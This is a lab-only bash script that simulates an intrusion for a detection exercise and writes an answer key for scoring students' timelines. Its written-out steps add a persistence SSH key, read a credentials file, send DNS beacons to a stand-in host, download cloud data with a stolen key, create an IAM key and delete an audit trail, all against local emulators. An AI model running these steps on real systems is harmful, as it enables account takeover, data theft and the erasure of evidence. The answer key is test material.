#!/usr/bin/env bash
# simulate_013.sh (LAB ONLY): SIM-2026-013 for the Stage 8 project. Plays an attacker from 127.0.0.66 using the external IT
# supplier's key for extit-adm. Writes the ANSWER KEY to answer-key/truth.txt: don't read it until you've scored your timeline.
set -u; cd "$(dirname "$0")/.."; L=/home/student/labs/cybersecurity_engineering/p5v2; K=answer-key/truth.txt; M=P8-V9-SIM
grep -q '^status: approved' sim/sim-plan.yaml && [ "$(hostname)" = lab-vm ] || { echo REFUSED; exit 1; }
w() { grep -o "$1: \"[^\"]*\"" sim/sim-plan.yaml | cut -d'"' -f2; }
now=$(date +%s); [ $now -ge $(date -d "$(w start)" +%s) ] && [ $now -le $(date -d "$(w end)" +%s) ] || { echo "REFUSED: outside window"; exit 1; }
truth() { echo "$(date -u +%FT%T.%3NZ) $*" >> $K; }
: > $K; bash $L/stop.sh >/dev/null 2>&1; rm -f $L/col/{sshd.log,dns.log,cloud_recording.jsonl}
bash $L/start.sh plan >/dev/null 2>&1; sleep 2
# ---- setup (not part of the incident) ----
# extit-adm = the external IT supplier's admin account (Stage 2). Pre-state saved for cleanup.
mkdir -p out/pre
if [ -f out/pre/authorized_keys-extit-adm ]; then cp out/pre/authorized_keys-extit-adm ~extit-adm/.ssh/authorized_keys   # re-run: start from the saved pre-state
else getent shadow extit-adm | cut -d: -f2 > out/pre/extit-adm.passwd-field; cp ~extit-adm/.ssh/authorized_keys out/pre/authorized_keys-extit-adm; fi
usermod -p '*' extit-adm                                   # key-only login (a locked '!' account can't log in at all)
[ -f keys/supplier ] || ssh-keygen -q -t ed25519 -N '' -C "$M supplier laptop key (lab)" -f keys/supplier
[ -f keys/attacker2 ] || ssh-keygen -q -t ed25519 -N '' -C "$M attacker persistence key (lab)" -f keys/attacker2
cat keys/supplier.pub >> ~extit-adm/.ssh/authorized_keys
install -d -m 755 /etc/examplevet
printf 'BACKUP_BUCKET=examplevet-backups\nAWS_ACCESS_KEY_ID=AKIDLABEXAMPLE0003\nAWS_SECRET_ACCESS_KEY=lab-only-fake\n# %s fake lab key\n' $M > /etc/examplevet/backup.env
chgrp extit-adm /etc/examplevet/backup.env; chmod 640 /etc/examplevet/backup.env
# collection: extit-adm command execution, key-file and config-file watches (the lab's plan, extended for this account)
auditctl -a always,exit -F arch=b64 -S execve -F uid=30040 -k admin_exec
auditctl -w /home/extit-adm/.ssh/authorized_keys -p wa -k ssh_keys
auditctl -w /etc/examplevet/backup.env -p r -k cred_read
python3 - <<P
import boto3
kw=dict(endpoint_url="http://127.0.0.1:4566",region_name="eu-west-2",aws_access_key_id="AKIDLABSETUP0002",aws_secret_access_key="lab")
s3=boto3.client("s3",**kw); ct=boto3.client("cloudtrail",**kw); iam=boto3.client("iam",**kw)
for b in ("examplevet-backups","examplevet-trail"): s3.create_bucket(Bucket=b,CreateBucketConfiguration={"LocationConstraint":"eu-west-2"})
s3.put_object(Bucket="examplevet-backups",Key="exports/appointments-2026-10.csv",Body=b"id,date,owner,pet\n1,2026-10-02,Fictional Owner,Dog\n")
iam.create_user(UserName="backup-job")
ct.create_trail(Name="examplevet-audit",S3BucketName="examplevet-trail"); ct.start_logging(Name="examplevet-audit")
P
truth "SETUP done (setup key AKIDLABSETUP0002; extit-adm key-only + supplier key; not part of the incident)"; sleep 3
SSH="ssh -q -i keys/supplier -p 2222 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -b 127.0.0.66 extit-adm@127.0.0.1"
truth "S1 identity: SSH login extit-adm from 127.0.0.66 with the supplier's key (T1078)"
$SSH "id; uname -a; sleep 2; echo '$(cat keys/attacker2.pub)' >> ~/.ssh/authorized_keys; sleep 2; cat /etc/examplevet/backup.env > /dev/null" &
sleep 1; truth "S2 endpoint: discovery (id, uname) (T1033, T1082)"; sleep 2
truth "S3 endpoint: persistence, second key added to extit-adm's authorized_keys (T1098.004)"; sleep 2
truth "S4 endpoint: read /etc/examplevet/backup.env (T1552.001)"; wait; sleep 3
truth "S5 network: 3 DNS beacons to sync.cdn-relay.example (T1071.004)"
$SSH 'for i in 1 2 3; do dig +short +tries=1 +time=1 @127.0.0.2 sync.cdn-relay.example >/dev/null; sleep 1; done'
sleep 2
truth "S6 cloud: stolen key downloads appointments-2026-10.csv (T1530)"
python3 - <<P
import boto3
kw=dict(endpoint_url="http://127.0.0.1:4566",region_name="eu-west-2",aws_access_key_id="AKIDLABEXAMPLE0003",aws_secret_access_key="lab")
s3=boto3.client("s3",**kw); s3.list_objects_v2(Bucket="examplevet-backups"); s3.get_object(Bucket="examplevet-backups",Key="exports/appointments-2026-10.csv")["Body"].read()
P
sleep 3
truth "S7 cloud: stolen key creates a new access key for backup-job (T1098.001)"
python3 -c "
import boto3; boto3.client('iam',endpoint_url='http://127.0.0.1:4566',region_name='eu-west-2',aws_access_key_id='AKIDLABEXAMPLE0003',aws_secret_access_key='lab').create_access_key(UserName='backup-job')" >/dev/null
sleep 3
truth "S8 cloud: stolen key deletes the audit trail (T1685.002)"
python3 -c "
import boto3; boto3.client('cloudtrail',endpoint_url='http://127.0.0.1:4566',region_name='eu-west-2',aws_access_key_id='AKIDLABEXAMPLE0003',aws_secret_access_key='lab').delete_trail(Name='examplevet-audit')"
sleep 2; truth "END"
# collect raw evidence as an analyst would receive it (no answer key)
cp $L/col/sshd.log $L/col/dns.log $L/col/cloud_recording.jsonl collected/
for k in admin_exec cred_read ssh_keys; do ausearch -i -k $k --start today > collected/audit-$k.txt 2>/dev/null; done
cp ~extit-adm/.ssh/authorized_keys collected/authorized_keys-extit-adm.txt
# verify every step really happened; an answer key for steps that didn't is worse than none (run 1 lesson)
v() { if eval "$2"; then echo "VERIFIED $1"; else echo "FAILED $1"; truth "FAILED $1"; F=1; fi; }; F=0
v S1 "grep -q 'Accepted publickey for extit-adm from 127.0.0.66' collected/sshd.log"
v S2 "grep -q 'uname' collected/audit-admin_exec.txt"
v S3 "[ \$(wc -l < collected/authorized_keys-extit-adm.txt) -eq 3 ] && grep -q 'type=PATH.*authorized_keys' collected/audit-ssh_keys.txt"
v S4 "grep -q 'name=/etc/examplevet/backup.env' collected/audit-cred_read.txt"
v S5 "[ \$(grep -c 'query.*sync.cdn-relay.example' collected/dns.log) -eq 3 ]"
v S6 "grep -q 'appointments-2026-10.csv' collected/cloud_recording.jsonl"
v S7 "python3 -c \"import json,base64,sys; sys.exit(0 if any(b'CreateAccessKey' in base64.b64decode(r['body']) for r in map(json.loads, open('collected/cloud_recording.jsonl')) if r.get('body_encoded')) else 1)\""   # IAM bodies are base64 in the recording (run 2 lesson)
v S8 "grep -q 'DeleteTrail' collected/cloud_recording.jsonl"
echo "collected: $(ls collected | tr '\n' ' ')"; exit $F
